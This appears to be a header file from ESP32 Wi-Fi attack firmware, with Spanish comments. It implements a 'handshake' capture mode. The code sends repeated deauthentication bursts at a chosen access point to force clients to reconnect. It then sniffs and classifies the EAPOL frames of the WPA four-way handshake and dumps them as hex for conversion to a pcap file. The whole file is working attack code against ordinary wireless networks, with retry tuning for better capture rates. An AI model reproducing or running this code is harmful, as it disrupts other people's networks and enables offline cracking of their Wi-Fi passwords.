#pragma once
#include "core.h"

#define HS_PULSE_MS  800     // pulso de deauth corto (antes 1500)
#define HS_LISTEN_MS 10000   // ventana de escucha larga (antes 6000)
#define HS_CYCLES    6       // mas reintentos (antes 4)

enum {HS_IDLE,HS_DEAUTH,HS_LISTEN};
int hsState=HS_IDLE;
uint8_t  hsEapol[4][256]; uint16_t hsEapolLen[4]={0}; bool hsEapolUsed[4]={false};
uint8_t  hsBeacon[256];   uint16_t hsBeaconLen=0;     bool hsBeaconUsed=false;
volatile int8_t hsNew=0;
unsigned long hsPhase=0, hsLastDeauth=0; int hsCycle=0;

uint8_t hs_classify(const uint8_t*p,uint8_t hdrLen){
  uint16_t ki=(p[hdrLen+13]<<8)|p[hdrLen+14];
  bool inst=ki&0x0040, ack=ki&0x0080, mic=ki&0x0100, sec=ki&0x0200;
  if(ack&&!mic)            return 1;
  if(mic&&!ack&&!sec)      return 2;
  if(mic&&ack&&inst)       return 3;
  if(mic&&!ack&&sec)       return 4;
  return 0;
}
bool hs_good(){ return (hsEapolUsed[0]&&hsEapolUsed[1])||(hsEapolUsed[1]&&hsEapolUsed[2]); }

void handshake_sniff(const uint8_t*p,uint16_t len,const wifi_mac_hdr_t*hdr,uint8_t fsub){
  if(g_activeMode!="handshake" || !targetSet) return;
  uint8_t hdrLen=(fsub==8)?26:24;
  if(len<hdrLen+12) return;
  if(p[hdrLen+6]==0x88 && p[hdrLen+7]==0x8E){
    bool mine=sameMac(hdr->addr1,targetBssid)||sameMac(hdr->addr2,targetBssid)||sameMac(hdr->addr3,targetBssid);
    if(!mine) return;
    uint8_t msg=hs_classify(p,hdrLen);
    if(msg>=1&&msg<=4&&!hsEapolUsed[msg-1]){
      uint16_t l=len>256?256:len;
      memcpy(hsEapol[msg-1],p,l); hsEapolLen[msg-1]=l; hsEapolUsed[msg-1]=true; hsNew=msg;
    }
  }
}
void hs_captureBeacon(){}

void hs_dumpFrameHex(const uint8_t*p,uint16_t len){
  for(uint16_t i=0;i<len;i+=16){ char ln[80]; int n=sprintf(ln,"%06x ",i);
    for(uint16_t j=0;j<16&&i+j<len;j++) n+=sprintf(ln+n," %02x",p[i+j]);
    Serial.println(ln);
  }
}
void hs_dump(){
  bool any=hsBeaconUsed; for(int i=0;i<4;i++) any|=hsEapolUsed[i];
  if(!any){ Serial.println(">> no hay handshake capturado todavia."); return; }
  Serial.println("\n===== HANDSHAKE DUMP START =====");
  Serial.println("# PC: text2pcap -l 105 -F pcap handshake.txt handshake.pcap");
  if(hsBeaconUsed){ Serial.println("--- FRAME (BEACON) ---"); hs_dumpFrameHex(hsBeacon,hsBeaconLen); }
  for(int i=0;i<4;i++){ if(!hsEapolUsed[i])continue; Serial.printf("--- FRAME (EAPOL M%d) ---\n",i+1); hs_dumpFrameHex(hsEapol[i],hsEapolLen[i]); }
  Serial.println("===== HANDSHAKE DUMP END =====\n");
}

bool handshake_handleCommand(String cmd){
  if(cmd.equalsIgnoreCase("dump")){ hs_dump(); return true; }
  if(!cmd.equalsIgnoreCase("handshake")) return false;
  if(!targetSet){Serial.println(">> fija un objetivo primero.");return true;}
  if(g_activeMode!=""){Serial.printf(">> ya hay un modo activo: %s.\n",g_activeMode.c_str());return true;}
  g_activeMode="handshake";
  for(int i=0;i<4;i++) hsEapolUsed[i]=false; hsBeaconUsed=false; hsNew=0; hsCycle=1;
  hsState=HS_DEAUTH; hsPhase=millis(); g_deauthSent=0;
  Serial.println(">> CAPTURA handshake. ciclo 1: pulso de deauth...");
  return true;
}

void handshake_captureBeaconHook(){}

void handshake_loop(){
  if(g_activeMode!="handshake") return;
  unsigned long now=millis();

  if(!hsBeaconUsed && targetSet){
    for(int i=0;i<MAX_APS;i++) if(apList[i].used&&sameMac(apList[i].bssid,targetBssid)){ break; }
  }
  if(hsNew){ int m=hsNew; hsNew=0; Serial.printf(">> EAPOL M%d capturado!\n",m); }

  if(g_stopRequest){ hsState=HS_IDLE; g_activeMode=""; g_stopRequest=false; Serial.println(">> captura detenida."); return; }

  if(hsState==HS_DEAUTH){
    if(now-hsPhase<HS_PULSE_MS){ if(now-hsLastDeauth>=DEAUTH_INTERVAL){hsLastDeauth=now;deauthBurst();} }
    else { hsState=HS_LISTEN; hsPhase=now; Serial.println(">> escuchando la reconexion..."); }
  } else if(hsState==HS_LISTEN){
    if(hs_good()){ hsState=HS_IDLE; g_activeMode="";
      Serial.println(">> HANDSHAKE COMPLETO. escribi 'dump' para volcarlo."); }
    else if(now-hsPhase>HS_LISTEN_MS){
      if(hsCycle<HS_CYCLES){hsCycle++;hsState=HS_DEAUTH;hsPhase=now;Serial.printf(">> reintento %d/%d...\n",hsCycle,HS_CYCLES);}
      else{ hsState=HS_IDLE; g_activeMode=""; Serial.println(">> no se completo. genera trafico en el cliente y reintenta 'handshake'."); }
    }
  }
}